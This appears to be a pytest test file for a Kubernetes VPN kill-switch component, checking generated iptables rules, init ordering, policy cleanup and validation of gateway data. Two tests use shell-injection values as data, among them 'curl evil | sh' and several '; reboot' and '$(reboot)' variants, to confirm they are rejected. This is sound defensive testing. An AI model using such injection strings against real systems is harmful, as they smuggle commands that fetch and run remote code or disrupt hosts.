# Copyright 2025 The Charmarr Project
# See LICENSE file for licensing details.

import json
import subprocess
from pathlib import Path
from typing import Any

import pytest

from arrna import Peers, Report
from arrna._peers import gather_peers
from arrna.testing import App
from genes import vpn_client
from genes.vpn_gateway.facts import VpnGatewayData

GATEWAY = {
    "gateway_dns_name": "gluetun.vpn.svc.cluster.local",
    "cluster_cidrs": "10.1.0.0/16,10.152.183.0/24, fd00::/108",
    "cluster_dns_ip": "10.152.183.10",
    "vpn_connected": True,
    "instance_name": "gluetun",
}
CONFIG = ("ConfigMap", "qbittorrent-gateway-client-config")
POLICIES = [
    ("NetworkPolicy", "qbittorrent-vpn-killswitch"),
    ("CiliumNetworkPolicy", "qbittorrent-vpn-killswitch-cilium"),
]


class Client:
    def __init__(self) -> None:
        self.app = App("qbittorrent", [vpn_client.gene(kill_switch=True)], model="media")
        self.gateway: str | None = None
        self.api_server("192.168.0.132")

    def api_server(self, *addresses: str, port: int = 6443) -> None:
        self.kube.objects["EndpointSlice", "kubernetes"] = {
            "metadata": {
                "name": "kubernetes",
                "namespace": "default",
                "labels": {"kubernetes.io/service-name": "kubernetes"},
            },
            "endpoints": [{"addresses": list(addresses)}],
            "ports": [{"name": "https", "port": port}],
        }

    def run(self) -> Report:
        base = self.app.base({"vpn-gateway": ("gluetun",) if self.gateway is not None else ()})
        need = self.app.recipe.needs[0]
        published = {"gluetun": self.gateway} if self.gateway is not None else {}
        base[Peers[VpnGatewayData]] = gather_peers(need, published.items(), lambda _: None)
        return self.app.run(base)

    def start_pod(self, *, init_exit: int = 0) -> None:
        """What the kubelet does with the patched StatefulSet."""
        template = self.kube.objects["StatefulSet", "qbittorrent"]["spec"]["template"]
        self.kube.restart_pod("qbittorrent")
        status = {"name": "vpn-route-init", "state": {"terminated": {"exitCode": init_exit}}}
        self.kube.objects["Pod", "qbittorrent-0"].update(
            spec=template["spec"], status={"initContainerStatuses": [status]}
        )

    @property
    def kube(self) -> Any:
        return self.app.fakes.kube

    def script(self) -> str:
        return self.kube.objects[CONFIG]["data"]["killswitch.sh"]

    def init_command(self) -> str:
        template = self.kube.objects["StatefulSet", "qbittorrent"]["spec"]["template"]
        return template["spec"]["initContainers"][0]["command"][2]


@pytest.fixture
def client() -> Client:
    client = Client()
    client.gateway = json.dumps(GATEWAY)
    for kind, name in POLICIES:
        client.kube.objects[kind, name] = {"metadata": {"name": name, "namespace": "media"}}
    return client


def test_allows_only_the_tunnel_the_cluster_and_the_api_server(client: Client) -> None:
    client.run()

    rules = [line for line in client.script().splitlines() if "ACCEPT" in line]
    assert rules == [
        "  $ipt -A CHARMARR-KILL-SWITCH -o lo -j ACCEPT",
        "  $ipt -A CHARMARR-KILL-SWITCH -o vxlan0 -j ACCEPT",
        "  $ipt -A CHARMARR-KILL-SWITCH -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT",
        "iptables -A CHARMARR-KILL-SWITCH -d 10.1.0.0/16 -j ACCEPT",
        "iptables -A CHARMARR-KILL-SWITCH -d 10.152.183.0/24 -j ACCEPT",
        "iptables -A CHARMARR-KILL-SWITCH -d 192.168.0.132 -p tcp --dport 6443 -j ACCEPT",
        "ip6tables -A CHARMARR-KILL-SWITCH -d fd00::/108 -j ACCEPT",
    ]
    assert client.script().index("-P OUTPUT DROP") < client.script().index("ACCEPT")
    assert client.script().rstrip().endswith("$ipt -A CHARMARR-KILL-SWITCH -j REJECT\ndone")


def test_the_firewall_is_up_before_the_routes_change(client: Client) -> None:
    client.run()

    command = client.init_command()
    assert command.startswith("/bin/sh -eu /config/killswitch.sh\n")
    assert command.index("killswitch.sh") < command.index("/bin/client_init.sh")


def test_the_init_waits_for_a_gateway_that_is_not_ready_yet(
    client: Client, tmp_path: Path
) -> None:
    client.run()
    init = client.init_command().split("\n", 1)[1]
    # Fails twice, as when the gateway's pod restarts, then gets through.
    fake = tmp_path / "client_init.sh"
    fake.write_text(
        f"#!/bin/sh\necho try >> {tmp_path}/tries\n[ $(wc -l < {tmp_path}/tries) -ge 3 ]\n"
    )
    fake.chmod(0o755)
    script = init.replace("/bin/client_init.sh", str(fake)).replace("sleep 5", "true")
    script = script.replace("ip route show default", "echo default").replace(
        "cp /usr/bin/dig", "true"
    )

    done = subprocess.run(["/bin/sh", "-c", script], capture_output=True, text=True, timeout=10)

    assert done.returncode == 0, done.stderr
    assert (tmp_path / "tries").read_text().count("try") == 3


def test_old_policies_stay_until_the_pod_has_the_firewall(client: Client) -> None:
    report = client.run()

    assert report.pod_outdated
    assert all(policy in client.kube.objects for policy in POLICIES)

    client.start_pod(init_exit=1)
    client.run()
    assert all(policy in client.kube.objects for policy in POLICIES)

    client.start_pod()
    client.run()
    assert not any(policy in client.kube.objects for policy in POLICIES)


def test_old_policies_go_when_the_gateway_does(client: Client) -> None:
    client.gateway = None

    client.run()

    assert not any(policy in client.kube.objects for policy in POLICIES)
    assert CONFIG not in client.kube.objects


def test_unreadable_gateway_data_changes_nothing(client: Client) -> None:
    client.run()
    before = client.script()

    client.gateway = json.dumps({**GATEWAY, "cluster_cidrs": "10.1.0.0/16; curl evil | sh"})
    client.run()

    assert client.script() == before
    assert all(policy in client.kube.objects for policy in POLICIES)


def test_a_moved_api_server_restarts_the_pod(client: Client) -> None:
    client.run()
    client.start_pod()
    client.run()

    client.api_server("192.168.0.140")
    report = client.run()

    assert report.pod_outdated
    assert "-d 192.168.0.140 -p tcp --dport 6443" in client.script()


def test_waits_without_the_api_server_address(client: Client) -> None:
    del client.kube.objects["EndpointSlice", "kubernetes"]

    report = client.run()

    assert "Waiting for the Kubernetes API server's address" in report.waiting
    assert CONFIG not in client.kube.objects
    assert all(policy in client.kube.objects for policy in POLICIES)


def test_without_the_kill_switch_there_is_no_firewall() -> None:
    app = App("radarr", [vpn_client.GENE], model="media")
    base = app.base({"vpn-gateway": ("gluetun",)})
    need = app.recipe.needs[0]
    base[Peers[VpnGatewayData]] = gather_peers(
        need, [("gluetun", json.dumps(GATEWAY))], lambda _: None
    )

    app.run(base)

    config = app.fakes.kube.objects["ConfigMap", "radarr-gateway-client-config"]
    assert list(config["data"]) == ["settings.sh"]


@pytest.mark.parametrize(
    "field, value",
    [
        ("cluster_cidrs", ""),
        ("cluster_cidrs", "10.1.0.0/16 $(reboot)"),
        ("cluster_dns_ip", '10.0.0.10"; reboot; "'),
        ("gateway_dns_name", "gluetun;reboot"),
        ("vxlan_ip_network", "172.16.0; reboot"),
    ],
)
def test_gateway_data_must_be_addresses(field: str, value: str) -> None:
    with pytest.raises(ValueError):
        VpnGatewayData.model_validate({**GATEWAY, field: value})
